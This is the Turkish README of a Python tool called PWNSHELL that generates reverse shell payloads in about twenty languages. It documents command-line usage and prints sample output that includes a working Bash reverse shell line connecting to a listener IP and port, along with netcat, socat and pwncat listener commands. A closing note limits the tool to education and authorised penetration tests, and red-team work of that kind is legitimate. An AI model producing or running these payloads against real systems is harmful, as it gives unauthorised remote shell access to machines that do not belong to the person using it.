# PWNSHELL

PWNSHELL, çeşitli programlama dilleri ve sistemler için reverse shell payload'ları oluşturan kullanımı kolay bir Python aracıdır.

## Özellikler

- 20'den fazla farklı reverse shell payload seçeneği
- Kolay kullanımlı interaktif arayüz
- Otomatik listener komut önerileri
- Payload'ları dosyaya kaydetme özelliği
- Argüman desteği (CLI)

## Desteklenen Reverse Shell'ler

1. Bash TCP
2. Bash UDP
3. Python Standard
4. Python3 One-liner
5. PHP System
6. PHP Advanced
7. Perl Socket
8. Ruby TCP
9. Netcat Traditional
10. Netcat OpenBSD
11. Socat TCP
12. Telnet Pipe
13. Node.js Child Process
14. Java Runtime
15. Go Lang TCP
16. Dart IO
17. C Source Code
18. PowerShell TCP
19. AWK TCP
20. Lua Socket

## Kullanım

```bash
python pwnshell.py [-h] [-l LHOST] [-p LPORT] [-o OUTPUT]
```

### Parametreler

- `-h, --help`: Yardım mesajını gösterir
- `-l, --lhost`: Local IP adresi (dinleyici IP)
- `-p, --lport`: Local port (dinleyici port)
- `-o, --output`: Payload'ın kaydedileceği dosya adı

### Örnek Kullanım

1. İnteraktif mod:
```bash
python pwnshell.py
```

2. Argümanlarla kullanım:
```bash
python pwnshell.py -l 192.168.1.100 -p 4444
```

3. Payload'ı dosyaya kaydetme:
```bash
python pwnshell.py -l 192.168.1.100 -p 4444 -o my_payload.txt
```

## Çıktı Örneği

```
 ____   __    __ _  ____  _  _  ____  __    __   
(  _ \ /__\  (  ( \/ ___)/ )( \(  __)(  )  (  )  
 )___//(__)\  \/\/ \___ \) __ ( ) _) / (_/\/ (_/\
(__) (__)(__)_|\_)(____/\_)(_/(____)\____/\____/
                                
           [ PWNSHELL v1.0 by lokidres ]

📋 MEVCUT REVERSE SHELL PAYLOADLARI
============================================================
 1. Bash TCP
 2. Bash UDP
 3. Python Standard
 4. Python3 One-liner
...

🎯 Seçiminiz: 1

💻 PAYLOAD:
============================================================
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1
============================================================

🔊 LİSTENER KOMUTLARI:
============================================================
Netcat      : nc -lvnp 4444
Ncat        : ncat -lvnp 4444
Socat       : socat file:`tty`,raw,echo=0 TCP-L:4444
PowerShell  : powershell -c "$listener = [System.Net.Sockets.TcpListener]4444; $listener.Start()..."
Rustcat     : rustcat -l -p 4444
Pwncat      : pwncat -l 4444
```

## Gereksinimler

- Python 3.x
- argparse modülü (standart kütüphanede mevcut)

## Kurulum

1. Repo'yu klonlayın veya `pwnshell.py` dosyasını indirin
2. Python 3.x'in yüklü olduğundan emin olun
3. Scripti çalıştırın:
```bash
python pwnshell.py
```

## Güvenlik Notu

Bu tool sadece eğitim ve yasal penetrasyon testleri için tasarlanmıştır. Kötüye kullanım ve yetkisiz sistemlere erişim yasal değildir.

## İletişim

Hata raporları, öneriler ve katkılar için GitHub üzerinden issue açabilirsiniz.

## Lisans

Bu proje açık kaynak olarak dağıtılmaktadır. Detaylar için LICENSE dosyasına bakınız.